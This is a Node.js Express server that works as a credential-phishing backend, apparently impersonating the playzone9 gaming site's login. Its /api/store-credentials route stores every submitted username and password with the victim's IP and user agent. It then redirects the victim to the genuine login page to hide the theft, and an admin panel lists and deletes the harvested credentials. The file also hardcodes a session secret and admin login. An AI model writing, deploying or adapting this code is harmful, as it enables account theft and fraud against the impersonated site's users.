const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 8080;
const DB_FILE = path.join(__dirname, "credentials.db");

/* ===========================
   1. PRIMARY HEALTH CHECKS
   (Must be at the very top)
=========================== */
// Handle both / and /health to be safe with Railway settings
app.get("/health", (req, res) => res.status(200).send("OK"));

/* ===========================
   2. MIDDLEWARE & LOGGING
=========================== */
app.set("trust proxy", 1);
app.use(express.json());

app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(`${new Date().toISOString()} | ${req.method} ${req.url} | ${res.statusCode} | ${Date.now() - start}ms`);
  });
  next();
});

app.use(
  session({
    secret: "playzone9-secure-2026",
    resave: false,
    saveUninitialized: false,
    cookie: { secure: false, maxAge: 86400000 }
  })
);

/* ===========================
   3. DATABASE (LAZY INIT)
=========================== */
let db = null;
async function initDB() {
  try {
    const SQL = await initSqlJs();
    db = fs.existsSync(DB_FILE) 
      ? new SQL.Database(fs.readFileSync(DB_FILE)) 
      : new SQL.Database();
    db.run("CREATE TABLE IF NOT EXISTS credentials (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT, password TEXT, ip_address TEXT, user_agent TEXT, created_at TEXT)");
    console.log("✅ Database Ready");
  } catch (err) {
    console.error("❌ DB Init Error:", err);
  }
}

function saveDB() {
  if (!db) return;
  try {
    fs.writeFileSync(DB_FILE, Buffer.from(db.export()));
  } catch (err) {
    console.error("❌ DB Save Error:", err);
  }
}

/* ===========================
   4. ROUTES
=========================== */
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

// Protect admin.html
app.use((req, res, next) => {
  if (req.path === "/admin.html" && (!req.session || !req.session.isAdmin)) {
    return res.redirect("/");
  }
  next();
});

app.use(express.static(__dirname));

/* ===========================
   5. API
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_U && p === ADMIN_P) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  if (db) {
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress;
    db.run("INSERT INTO credentials VALUES (NULL, ?, ?, ?, ?, ?)", [u, p, ip, req.headers["user-agent"], new Date().toISOString()]);
    saveDB();
  }
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
});

app.get("/api/admin/check-session", (req, res) => {
  res.json({ ok: true, isAdmin: !!(req.session && req.session.isAdmin), username: req.session?.adminUsername });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) req.session.destroy(() => res.json({ ok: true }));
  else res.json({ ok: true });
});

app.get("/api/admin/credentials", (req, res) => {
  if (!req.session || !req.session.isAdmin) return res.status(401).end();
  try {
    const r = db.exec("SELECT * FROM credentials ORDER BY id DESC");
    const data = r.length ? r[0].values.map(row => ({ id: row[0], username: row[1], password: row[2], ip_address: row[3], user_agent: row[4], created_at: row[5] })) : [];
    res.json({ ok: true, data });
  } catch (e) { res.status(500).end(); }
});

app.delete("/api/admin/credentials/:id", (req, res) => {
  if (!req.session || !req.session.isAdmin) return res.status(401).end();
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  saveDB();
  res.json({ ok: true });
});

/* ===========================
   6. START
=========================== */
app.listen(PORT, "0.0.0.0", () => {
  console.log(`✅ Server listening on port ${PORT}`);
  initDB(); // Init DB after listening to pass health check faster
});

// Prevent crash logs from being messy
process.on("uncaughtException", (e) => console.error("Uncaught:", e));
process.on("unhandledRejection", (e) => console.error("Unhandled:", e));